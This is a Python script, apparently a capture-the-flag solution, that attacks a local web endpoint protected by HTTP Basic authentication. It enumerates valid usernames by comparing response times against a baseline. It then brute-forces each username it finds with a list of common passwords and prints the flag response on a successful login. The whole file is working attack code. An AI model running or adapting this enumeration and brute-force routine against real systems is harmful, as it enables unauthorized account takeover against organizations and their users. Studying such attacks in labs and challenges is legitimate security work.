import requests
import time
import base64
import statistics

TARGET = "http://127.0.0.1:8000/protected"

# Adjust according to your challenge setup
CANDIDATE_USERS = [
    "admin",
    "hr",
    "hr_director",
    "senior_recruiter",
    "talent_manager",
    "guest",
    "test",
]

REQUESTS_PER_USER = 20
TIME_THRESHOLD_FACTOR = 1.5  # how much slower than baseline

def measure_time(username, password="wrongpassword123"):
    auth = base64.b64encode(f"{username}:{password}".encode()).decode()
    headers = {
        "Authorization": f"Basic {auth}"
    }

    start = time.perf_counter()
    requests.get(TARGET, headers=headers)
    end = time.perf_counter()

    return end - start


def average_time(username):
    timings = []
    for _ in range(REQUESTS_PER_USER):
        t = measure_time(username)
        timings.append(t)
    return statistics.mean(timings)


print("[*] Measuring baseline (non-existing user)...")

baseline = average_time("nonexistent_user_987654")
print(f"[+] Baseline average: {baseline:.5f}s\n")

valid_users = []

for user in CANDIDATE_USERS:
    avg = average_time(user)
    print(f"[+] {user:20} -> {avg:.5f}s")

    if avg > baseline * TIME_THRESHOLD_FACTOR:
        valid_users.append(user)

print("\n[+] Valid usernames detected:", valid_users)


# ===============================
# OPTIONAL: attempt password brute
# ===============================

COMMON_PASSWORDS = [
    "password",
    "admin123",
    "TalentSync2026",
    "hr2026",
    "recruitment",
]

def try_login(username):
    for password in COMMON_PASSWORDS:
        auth = base64.b64encode(f"{username}:{password}".encode()).decode()
        headers = {
            "Authorization": f"Basic {auth}"
        }

        r = requests.get(TARGET, headers=headers)

        if r.status_code == 200:
            print(f"\n[🔥] SUCCESS LOGIN: {username}:{password}")
            print("\n[FLAG RESPONSE]")
            print(r.text)
            return True

    return False


for user in valid_users:
    print(f"\n[*] Attempting password brute for {user}")
    if try_login(user):
        break
